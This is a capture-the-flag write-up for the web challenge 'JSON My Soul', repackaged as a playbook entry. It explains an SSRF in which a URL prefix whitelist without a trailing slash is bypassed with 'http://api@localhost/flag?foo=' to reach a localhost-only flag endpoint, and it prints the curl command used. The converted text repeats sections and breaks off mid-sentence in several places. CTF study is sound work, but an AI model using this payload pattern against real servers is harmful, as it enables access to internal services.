---
id: challenge-json-my-soul-3e8b13
name: JSON My Soul
description: Author: @siunam 38 solves / 115 points Intended difficulty: Easy
category: web
triggers: [json my soul, ssrf, puctf 2025, json, soul]
tools: [burpsuite, curl, python, file, docker]
artifacts: [.gz, .yml, .json]
requires: [target]
auto: false
trusted: false
priority: 30
network: true
validation: imported
source_playbook: siunam321-ctf-writeups-37dc10c5a84a
source_type: challenge
version: 1.0.0
level: technique
depends_on: [web-category-overview]
references: [skill:web-category-overview]
created_at: 2026-12-20
updated_at: 2026-12-20
evaluation_status: unverified
---
# JSON My Soul

> Converted from a challenge write-up. **Reference only:** this is
> challenge-specific evidence, not a reusable technique. Keep
> `auto: false` and `trusted: false` unless a generic technique is
> extracted and separately tested.

**Source:** `siunam321-ctf-writeups-37dc10c5a84a.json` (`TECH-60787CDBCEDE114B`)
**Source validation:** `imported`

## When to use

- JSON My Soul
- ssrf
- PUCTF 2025

## Steps

### 1. Enumeration

Index page: In here, it seems like this web application is a simple weather application. Let's try to click the "Get Latest Weather Information" button! Burp Suite HTTP history: When we clicked that button, it'll send a GET request to /api/weather with parameter url. After that, the server responds us with a JSON object. Hmm... Let's try to read this web application to have a better understanding in it. In this challenge, we can download a file: After reading the source code a little bit, we kno

```bash
┌[siunam♥Mercury]-(~/ctf/PUCTF-2025/Web-Exploitation/JSON-My-Soul)-[2025.04.29|14:35:53(HKT)]
└> file JSON-My-Soul.tar.gz
JSON-My-Soul.tar.gz: gzip compressed data, from Unix, original size modulo 2^32 20480
┌[siunam♥Mercury]-(~/ctf/PUCTF-2025/Web-Exploitation/JSON-My-Soul)-[2025.04.29|14:35:53(HKT)]
└> tar -v --extract --file JSON-My-Soul.tar.gz
./
./api/
./api/src/
./api/src/app.py
./api/Dockerfile
./docker-compose.yml
./frontend/
./frontend/src/
./frontend/src/app.py
./frontend/src/templates/
./frontend/src/templates/index.html
./frontend/src/static/
./frontend/src/static/css/
./frontend/src/static/css/main.css
./frontend/Dockerfile
```

**Expected:** FLAG = os.environ.get('FLAG', '<REDACTED_FLAG>') [...] LOCALHOST_IP_ADDRESS = '127.0.0.1' [...] @app.route('/flag', methods=['GET']) def getFlag(): isClientAddressLocalhost = True if request.remote_addr == LOCALHOST_IP_ADDRESS else False if not isClientAddressLocalhost: return jsonify({'message': 'Try harder :D'}) return jsonify({'message': FLAG}) ... WHITELIST_API_URL = os.environ.get('WHITELIST_API_URL', 'http://api') API_ENDPOINT = '/api/weather' [...] @app.route(API_ENDPOINT, methods=['GET']

### 2. SSRF as a Service

In the whitelisted API URL, it's missing a forward slash (/) character at the end, which means we can make the api domain as a user information subcomponent (RFC 3986 3.2.1. User Information) and make the URL's host (domain) as localhost to perform SSRF (Server-Side Request Forgery) attack. SSRF vulnerability refers to a flaw that allows attackers to access internal services. But hang on, which port should we access? If we take a look at frontend/Dockerfile, we can see that this Flask web applic Documented artifact: GET /api/weather?url=http://api@localhost/flag HTTP/1.1 Host: chal.polyuctf.com:41342

**Expected:** [...] CMD ["gunicorn", "-w", "4", "app:app", "-b 0.0.0.0:80"] ... API_ENDPOINT = '/api/weather' [...] @app.route(API_ENDPOINT, methods=['GET']) def getWeatherInformation(): url = request.args.get('url', WHITELIST_API_URL).lower().strip() [...] try: apiResponse = requests.get(f'{url}{API_ENDPOINT}', allow_redirects=False) apiJsonData = apiResponse.json() except: return jsonify({'message': 'Something went wrong with the API service. Sorry!'}) [...] ... http://api@localhost/flag#

### 3. SSRF as a Service (command 2)

In the whitelisted API URL, it's missing a forward slash (/) character at the end, which means we can make the api domain as a user information subcomponent (RFC 3986 3.2.1. User Information) and make the URL's host (domain) as localhost to perform SSRF (Server-Side Request Forgery) attack. SSRF vulnerability refers to a flaw that allows attackers to access internal services. But hang on, which port should we access? If we take a look at frontend/Dockerfile, we can see that this Flask web applic Documented artifact: http://api@localhost/flag?foo=

**Expected:** [...] CMD ["gunicorn", "-w", "4", "app:app", "-b 0.0.0.0:80"] ... API_ENDPOINT = '/api/weather' [...] @app.route(API_ENDPOINT, methods=['GET']) def getWeatherInformation(): url = request.args.get('url', WHITELIST_API_URL).lower().strip() [...] try: apiResponse = requests.get(f'{url}{API_ENDPOINT}', allow_redirects=False) apiJsonData = apiResponse.json() except: return jsonify({'message': 'Something went wrong with the API service. Sorry!'}) [...] ... http://api@localhost/flag#

### 4. Exploitation

Armed with above information, we can send the following GET request to get the flag: Flag: <REDACTED_FLAG>

```bash
┌[siunam♥Mercury]-(~/ctf/PUCTF-2025/Web-Exploitation/JSON-My-Soul)-[2025.04.29|15:03:19(HKT)]
└> curl -s --get http://chal.polyuctf.com:41342/api/weather --data 'url=http://api@localhost/flag?foo=' | jq -r '.["message"]'
<REDACTED_FLAG>
```

### 5. Why I Made This Challenge

Originally, this challenge is something related to parser differential between JSON and XML, or how clean code can lead to vulnerability (Inspired from this LiveOverflow video: Authentication Bypass Using Root Array). I even named this challenge title: "JSON My Soul", which is a reference to one of many Hololive's memes, JDON My Soul. However, during my free time, I came across with this video from freeCodeCamp.org: JavaScript Security Vulnerabilities Tutorial – With Code Examples. In Brandon's

```bash
const allowedURLs = ["https://internal.myapp.com/data/countries.json", "https://internal.myapp.com/data/states.json"]
const url = req.query.url;

if (!allowedURLs.includes(url)) {
    return res.status(400).json({ error: "Bad URL" });
}
```

**Expected:** ┌[siunam♥Mercury]-(~/ctf/PUCTF-2025/Web-Exploitation/JSON-My-Soul)-[2025.04.29|15:17:43(HKT)] └> nodejs [...] > const allowedURLs = ["https://internal.myapp.com/data/countries.json", "https://internal.myapp.com/data/states.json"] [...] > allowedURLs.includes("http://localhost/?foo=https://internal.myapp.com/data/countries.json"); false ... > allowedURLs[0] = "https://internal.myapp.com"; [...] > allowedURLs[0].startsWith("https://internal.myapp.com"); true > allowedURLs[0].startsWith("https://in

### 6. Why I Made This Challenge (command 2)

Originally, this challenge is something related to parser differential between JSON and XML, or how clean code can lead to vulnerability (Inspired from this LiveOverflow video: Authentication Bypass Using Root Array). I even named this challenge title: "JSON My Soul", which is a reference to one of many Hololive's memes, JDON My Soul. However, during my free time, I came across with this video from freeCodeCamp.org: JavaScript Security Vulnerabilities Tutorial – With Code Examples. In Brandon's

```bash
> allowedURLs[0].startsWith("https://internal.myapp.com/data/countries.json");
true
```

**Expected:** ┌[siunam♥Mercury]-(~/ctf/PUCTF-2025/Web-Exploitation/JSON-My-Soul)-[2025.04.29|15:17:43(HKT)] └> nodejs [...] > const allowedURLs = ["https://internal.myapp.com/data/countries.json", "https://internal.myapp.com/data/states.json"] [...] > allowedURLs.includes("http://localhost/?foo=https://internal.myapp.com/data/countries.json"); false ... > allowedURLs[0] = "https://internal.myapp.com"; [...] > allowedURLs[0].startsWith("https://internal.myapp.com"); true > allowedURLs[0].startsWith("https://in

## Placeholders to review

`PUCTF`, `HKT`, `REDACTED_FLAG`

## Review checklist

- Replace challenge-specific paths, hostnames, hashes, and constants.
- Confirm the command works on a synthetic fixture.
- Set `auto: true` and `trusted: true` only after a successful test.
- Do not store live flags or credentials in this skill.
